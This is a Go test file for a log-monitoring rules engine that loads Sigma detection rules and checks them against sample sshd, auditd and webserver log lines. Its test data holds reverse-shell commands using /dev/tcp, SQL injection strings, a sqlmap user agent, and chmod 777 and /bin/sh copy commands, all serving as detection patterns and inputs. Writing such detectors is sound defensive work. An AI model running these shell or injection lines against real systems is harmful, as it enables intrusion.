package rules

import (
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
)

func loadSigma(t *testing.T, name, src string) *Rule {
	t.Helper()
	dir := t.TempDir()
	p := filepath.Join(dir, name)
	if err := os.WriteFile(p, []byte(src), 0o644); err != nil {
		t.Fatal(err)
	}
	rs, err := LoadFile(p)
	if err != nil {
		t.Fatal(err)
	}
	if len(rs) != 1 || rs[0].Sigma == nil {
		t.Fatalf("got %d rules, sigma=%v", len(rs), rs)
	}
	return rs[0]
}

func sigmaErr(t *testing.T, src string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), "r.yml")
	os.WriteFile(p, []byte(src), 0o644)
	_, err := LoadFile(p)
	if err == nil {
		t.Fatal("want error")
	}
	return err.Error()
}

func matches(r *Rule, app, msg string) bool {
	_, ok := r.Match(mkev("pve", app, msg, 0))
	return ok
}

func TestSigmaKeywords(t *testing.T) {
	r := loadSigma(t, "lnx_sshd_susp.yml", `
title: Suspicious OpenSSH Daemon Error
id: e76b413a-83d0-4b94-8e4c-85db4a5b8bdc
status: test
logsource: {product: linux, service: sshd}
detection:
  keywords:
    - 'unexpected internal error'
    - 'bad client public DH value'
    - 'Corrupted MAC on input'
  condition: keywords
falsepositives: [Unknown]
level: medium
`)
	if r.ID != "lnx_sshd_susp" || r.Severity != Medium || r.Sigma.Logsource != "linux/sshd" {
		t.Fatalf("rule = %+v", r)
	}
	if !strings.Contains(r.Description, "Falsklarm: Unknown") {
		t.Errorf("description %q", r.Description)
	}
	if !matches(r, "sshd", "fatal: CORRUPTED MAC on input. [preauth]") {
		t.Error("keyword should match case-insensitively")
	}
	if matches(r, "sudo", "Corrupted MAC on input") {
		t.Error("logsource sshd should not match sudo")
	}
	if matches(r, "sshd", "Accepted publickey for root") {
		t.Error("unexpected match")
	}
	a := run(t, NewEngine([]*Rule{r}, nil), mkev("fidma-db", "sshd-session", "Corrupted MAC on input", 0))
	if len(a) != 1 || a[0].Title != "Suspicious OpenSSH Daemon Error (fidma-db)" {
		t.Fatalf("alerts = %+v", a)
	}
}

func TestSigmaAllOfAndWildcards(t *testing.T) {
	r := loadSigma(t, "priv.yml", `
title: Privileged User Has Been Created
logsource: {product: linux}
detection:
  selection_new_user: ['new user']
  selection_uids_gids: ['GID=0,', 'UID=0,', 'GID=27,']
  condition: all of selection_*
level: high
`)
	if !matches(r, "useradd", "new user: name=john, UID=0, GID=0, home=/home/john, shell=/bin/bash") {
		t.Error("root user should match")
	}
	if matches(r, "useradd", "new user: name=anna, UID=1001, GID=1001, home=/home/anna") {
		t.Error("normal user should not match")
	}

	w := loadSigma(t, "w.yml", `
title: wildcard
logsource: {product: linux}
detection:
  sel: ['*/dev/tcp/*', 'bash -i >& ?dev']
  esc: ['literal\*star']
  condition: sel or esc
`)
	for msg, want := range map[string]bool{
		"bash -c 'exec 5<>/dev/tcp/10.0.0.1/4444'": true,
		"bash -i >& /dev/tcp/1.2.3.4/8080 0>&1":    true,
		"a literal*star here":                      true,
		"a literalXstar here":                      false,
		"nothing":                                  false,
	} {
		if got := matches(w, "x", msg); got != want {
			t.Errorf("%q: got %v want %v", msg, got, want)
		}
	}
}

func TestSigmaFieldModifiersAndNot(t *testing.T) {
	r := loadSigma(t, "auditd.yml", `
title: Suspicious commands
logsource: {product: linux, service: auditd}
detection:
  cmd1: {type: EXECVE, a0: chmod, a1: 777}
  cmd2: {type: EXECVE, a0: cp, a1|endswith: '/bin/sh'}
  filter: {a2|startswith: '/tmp/ok'}
  condition: 1 of cmd* and not filter
level: medium
`)
	if !matches(r, "audisp-syslog", `type=EXECVE msg=audit(1734530000.123:456): argc=3 a0="chmod" a1="777" a2="/srv/x"`) {
		t.Error("chmod 777 should match")
	}
	// auditd hex-encodes arguments with spaces.
	if !matches(r, "auditd", `type=EXECVE msg=audit(1.2:3): argc=3 a0="cp" a1=2F7573722F62696E2F7368 a2="/x y"`) {
		t.Error("hex argument should be decoded")
	}
	if matches(r, "auditd", `type=EXECVE msg=audit(1.2:3): argc=3 a0="cp" a1="/bin/sh" a2="/tmp/ok/1"`) {
		t.Error("filter should exclude")
	}
	if matches(r, "nginx", `type=EXECVE a0="chmod" a1="777"`) {
		t.Error("wrong logsource")
	}

	m := loadSigma(t, "mods.yml", `
title: mods
logsource: {product: linux}
detection:
  sel:
    src|cidr: 10.0.0.0/8
    port|gte: 1024
    user|re: '^adm[0-9]+$'
    action|contains|all: [del, user]
    missing: null
    host|exists: true
  condition: sel
`)
	if !matches(m, "x", `src=10.1.2.3 port=4444 user=adm7 action="userdel-user" x=1`) {
		t.Error("all modifiers should match")
	}
	if matches(m, "x", `src=192.168.1.1 port=4444 user=adm7 action="userdel-user"`) {
		t.Error("cidr should fail")
	}
	if matches(m, "x", `src=10.1.2.3 port=80 user=adm7 action="userdel-user"`) {
		t.Error("gte should fail")
	}
	if matches(m, "x", `src=10.1.2.3 port=4444 user=adm7 action="delete"`) {
		t.Error("contains|all should fail")
	}
	if matches(m, "x", `src=10.1.2.3 port=4444 user=adm7 action="userdel-user" missing=1`) {
		t.Error("null should fail when field present")
	}
}

func TestSigmaWebserverCaddy(t *testing.T) {
	r := loadSigma(t, "web_sqli.yml", `
title: SQL Injection Strings In URI
logsource: {category: webserver}
detection:
  selection: {cs-method: GET}
  keywords: ['=select ', 'UNION ALL SELECT', 'select%20database()']
  filter: {sc-status: 404}
  condition: selection and keywords and not filter
level: high
socd:
  id: web-sqli
  regex:
    message: '"client_ip":"(?P<client_ip>[^"]+)"'
  threshold: {count: 2, window: 10m, group_by: [client_ip]}
`)
	if r.ID != "web-sqli" || r.Threshold == nil {
		t.Fatalf("socd extension not applied: %+v", r)
	}
	line := func(method, uri string, status int) string {
		return `{"level":"info","logger":"http.log.access","msg":"handled request","request":{"remote_ip":"1.2.3.4","client_ip":"198.51.100.9","proto":"HTTP/2.0","method":"` +
			method + `","host":"app.example.com","uri":"` + uri + `","headers":{"User-Agent":["sqlmap/1.8"]}},"status":` + strconv.Itoa(status) + `}`
	}
	e := NewEngine([]*Rule{r}, nil)
	a := run(t, e,
		mkev("caddy", "caddy", line("GET", "/items?id=1 UNION ALL SELECT 1,2", 200), 0),
		mkev("caddy", "caddy", line("POST", "/items?id=1 UNION ALL SELECT 1,2", 200), 1),
		mkev("caddy", "caddy", line("GET", "/x?q=select%20database()", 404), 2),
		mkev("caddy", "caddy", line("GET", "/x?q=select%20database()", 200), 3),
	)
	if len(a) != 1 || a[0].Fields["client_ip"] != "198.51.100.9" || a[0].Count != 2 {
		t.Fatalf("alerts = %+v", a)
	}
	if a[0].Title != "SQL Injection Strings In URI från 198.51.100.9 mot app.example.com" || a[0].Fields["cs-method"] != "GET" {
		t.Errorf("title %q fields %v", a[0].Title, a[0].Fields)
	}

	ua := loadSigma(t, "ua.yml", `
title: UA
logsource: {category: webserver}
detection:
  selection: {cs-user-agent|startswith: 'sqlmap'}
  condition: selection
`)
	if !matches(ua, "caddy", line("GET", "/", 200)) {
		t.Error("user agent from Caddy headers should match")
	}
}

func TestSigmaUnsupported(t *testing.T) {
	for src, want := range map[string]string{
		"title: x\nlogsource: {product: windows, category: process_creation}\ndetection: {s: [a], condition: s}\n": "process_creation",
		"title: x\nlogsource: {product: linux}\ndetection: {s: [a], condition: s | count() > 5}\n":                 "aggregering",
		"title: x\nlogsource: {product: linux}\ndetection: {s: {f|wide: a}, condition: s}\n":                       "|wide",
		"title: x\nlogsource: {product: linux}\ndetection: {s: [a], condition: s and t}\n":                         "okänd sökning",
		"title: x\nlogsource: {product: linux}\ndetection: {s: [a], condition: 1 of x*}\n":                         "inga sökningar",
		"title: x\nname: c\ncorrelation: {type: event_count}\n":                                                    "korrelation",
	} {
		if got := sigmaErr(t, src); !strings.Contains(got, want) {
			t.Errorf("error %q, want %q", got, want)
		}
	}
}

func TestSigmaDeprecatedDisabledAndMixedDir(t *testing.T) {
	r := loadSigma(t, "old.yml", "title: x\nstatus: deprecated\nlogsource: {product: linux}\ndetection: {s: [a], condition: s}\nlevel: critical\n")
	if !r.Disabled || r.Severity != Critical {
		t.Fatalf("%+v", r)
	}
	// A directory may mix socd rules and Sigma rules.
	dir := t.TempDir()
	os.WriteFile(filepath.Join(dir, "a.yml"), []byte("id: native\ntitle: n\nseverity: low\nwhere: {app: sshd}\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "b.yml"), []byte("title: s\nlogsource: {product: linux}\ndetection: {s: [a], condition: s}\n"), 0o644)
	rs, err := LoadDir(dir)
	if err != nil || len(rs) != 2 {
		t.Fatalf("rules=%d err=%v", len(rs), err)
	}
	// Native rules still reject unknown keys.
	os.WriteFile(filepath.Join(dir, "c.yml"), []byte("id: typo\ntitle: n\nseverity: low\nwhree: {app: sshd}\n"), 0o644)
	if _, err := LoadDir(dir); err == nil || !strings.Contains(err.Error(), "whree") {
		t.Fatalf("want unknown field error, got %v", err)
	}
}
